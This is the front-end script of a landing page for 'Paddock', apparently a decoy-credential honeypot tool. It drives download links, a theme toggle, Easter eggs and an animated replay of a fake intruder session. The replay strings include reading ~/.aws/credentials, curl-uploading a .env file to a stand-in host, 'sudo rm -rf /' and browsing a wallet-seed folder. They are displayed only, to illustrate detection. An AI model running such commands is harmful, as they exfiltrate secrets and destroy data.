(function () {
  "use strict";
  var $ = function (s) { return document.querySelector(s); };
  var reduce = matchMedia("(prefers-reduced-motion: reduce)").matches;
  var REL = "https://github.com/brandongraff-dev/Paddock/releases/latest/download/";

  // OS-aware download button
  var ua = (navigator.userAgent + " " + (navigator.platform || "")).toLowerCase();
  var os = /win/.test(ua) ? "win" : /mac|iphone|ipad/.test(ua) ? "mac" : /linux|x11|cros/.test(ua) ? "linux" : "";
  var arm = /arm|aarch64/.test(ua);
  var pick = { win: ["Paddock-Setup.exe", "Download for Windows"], mac: [arm || os === "mac" ? "paddock_darwin_arm64.tar.gz" : "paddock_darwin_amd64.tar.gz", "Download for macOS"], linux: [arm ? "paddock_linux_arm64.tar.gz" : "paddock_linux_amd64.tar.gz", "Download for Linux"] }[os];
  if (pick) { $("#dl").href = REL + pick[0]; $("#dl").textContent = pick[1]; $("#dlnote").textContent = "Free, no account, no telemetry. " + (os === "mac" ? "Intel Mac? Grab the Intel build below." : "Other platforms below.") }
  document.querySelectorAll("[data-asset]").forEach(function (a) { a.href = REL + a.dataset.asset; });

  // copy buttons
  document.querySelectorAll(".cp").forEach(function (b) {
    b.addEventListener("click", function () {
      var t = b.previousElementSibling.textContent;
      var done = function () { b.textContent = "Copied"; setTimeout(function () { b.textContent = "Copy"; }, 1500); };
      if (navigator.clipboard) navigator.clipboard.writeText(t).then(done, function () { });
    });
  });

  // theme
  $("#theme").addEventListener("click", function () {
    var r = document.documentElement, light = getComputedStyle(r).getPropertyValue("--btnink").trim() === "#f4efe6";
    var next = light ? "dark" : "light"; r.dataset.theme = next;
    try { localStorage.setItem("paddock-theme", next); } catch (e) { }
  });

  // stage: size, door, neigh, konami
  var stage = $("#stage"), bubble = $("#bubble"), bt;
  function size() { stage.style.setProperty("--sw", stage.clientWidth + "px"); }
  size(); addEventListener("resize", size);
  function say(t, ms) { bubble.textContent = t; bubble.classList.add("on"); clearTimeout(bt); bt = setTimeout(function () { bubble.classList.remove("on"); }, ms || 1400); }
  $("#horse").addEventListener("click", function () { say("neigh"); });
  var armBtn = $("#arm");
  armBtn.addEventListener("click", function () {
    var shut = stage.classList.toggle("shut");
    armBtn.setAttribute("aria-pressed", shut);
    armBtn.textContent = shut ? "Stable door bolted. Disarm?" : "Arm the stable door";
    say(shut ? "armed!" : "neigh...", 1600);
  });
  var seq = "ArrowUp,ArrowUp,ArrowDown,ArrowDown,ArrowLeft,ArrowRight,ArrowLeft,ArrowRight,b,a", pos = [];
  addEventListener("keydown", function (e) {
    pos.push(e.key.length === 1 ? e.key.toLowerCase() : e.key); pos = pos.slice(-10);
    if (pos.join() === seq) { stage.classList.add("stampede"); say("STAMPEDE", 3000); setTimeout(function () { stage.classList.remove("stampede"); }, 6000); }
  });
  try { console.log("%cpaddock neigh", "font:600 14px monospace;color:#9fc2d8", "\n  psst: try the Konami code, or pet the horse."); } catch (e) { }

  // typing helper: lines are [cls, text, typed?]
  function esc(s) { return s.replace(/&/g, "&amp;").replace(/</g, "&lt;"); }
  function line(l) { return l[0] === "c" ? '<span class="p">$</span> ' + esc(l[1]) : '<span class="' + l[0] + '">' + esc(l[1]) + "</span>"; }

  var DEMO = [
    ["c", "paddock arm"],
    ["d", "planted 9 decoys (.aws, .env, .npmrc, id_ed25519, ...)"],
    ["d", "watching. the stable door is shut."],
    ["", ""],
    ["c", "paddock test"],
    ["g", "  ...pretending to be a thief"],
    ["r", "CAUGHT  a process read a decoy credential"],
    ["", "  file    ~/.aws/credentials  (decoy)"],
    ["", "  when    14:02:09"],
    ["a", "  chain   zsh > npm install left-padd > node"],
    ["d", "  tip     remove left-padd, rotate nothing: it was fake"],
    ["", "  neigh. one thief, caught."]
  ];
  var term = $("#term");
  function runDemo() {
    var i = 0, out = "";
    function next() {
      if (i >= DEMO.length) { setTimeout(function () { out = ""; i = 0; next(); }, 5000); return; }
      var l = DEMO[i++];
      if (l[0] === "c") {
        var n = 0;
        (function typeIt() {
          term.innerHTML = out + line(["c", l[1].slice(0, n)]) + '<span class="cur"></span>';
          if (n++ < l[1].length) setTimeout(typeIt, 55);
          else setTimeout(function () { out += line(l) + "\n"; term.innerHTML = out; setTimeout(next, 450); }, 350);
        })();
      } else { out += line(l) + "\n"; term.innerHTML = out + '<span class="cur"></span>'; setTimeout(next, l[0] === "r" ? 700 : 220); }
    }
    next();
  }
  if (reduce) term.innerHTML = DEMO.map(line).join("\n"); else runDemo();

  // replay player
  var RP = [
    [0, "c", "whoami"], [0.8, "", "deploy-bot"],
    [2, "c", "cat ~/.aws/credentials"], [3, "d", "[default]  aws_access_key_id = AKIA...NEIGH (not real)"],
    [5, "c", "curl -d @.env https://totally-legit.example/upload"], [7, "g", "uploading 1 file to the void... 200 OK (nobody home)"],
    [9, "c", "sudo rm -rf /"], [10.5, "r", "permission denied. also: it's a fake world, nothing runs."],
    [12, "c", "ls ~/Documents/crypto-wallet-seed"], [13, "a", "seed-phrase.txt  hunter2.txt  definitely-real-money.xlsx"],
    [15, "c", "exit"], [16, "d", "session over. thief spent 16s in the paddock."]
  ], END = 16.5, rpre = $("#replay"), scrub = $("#scrub"), rt = $("#rt"), rp = $("#rp"), cur = 0, timer = null;
  function draw(t) {
    cur = t; scrub.value = t / END * 100;
    rt.textContent = "0:" + ("0" + Math.floor(t)).slice(-2);
    rpre.innerHTML = RP.filter(function (x) { return x[0] <= t; }).map(function (x) { return line([x[1], x[2]]); }).join("\n");
  }
  function stop() { clearInterval(timer); timer = null; rp.textContent = "Play"; rp.setAttribute("aria-label", "Play replay"); }
  function play() {
    if (cur >= END) cur = 0;
    rp.textContent = "Pause"; rp.setAttribute("aria-label", "Pause replay");
    timer = setInterval(function () { draw(Math.min(END, cur + 0.1)); if (cur >= END) stop(); }, 100);
  }
  rp.addEventListener("click", function () { timer ? stop() : play(); });
  scrub.addEventListener("input", function () { draw(scrub.value / 100 * END); });
  draw(reduce ? END : 3.2);
})();
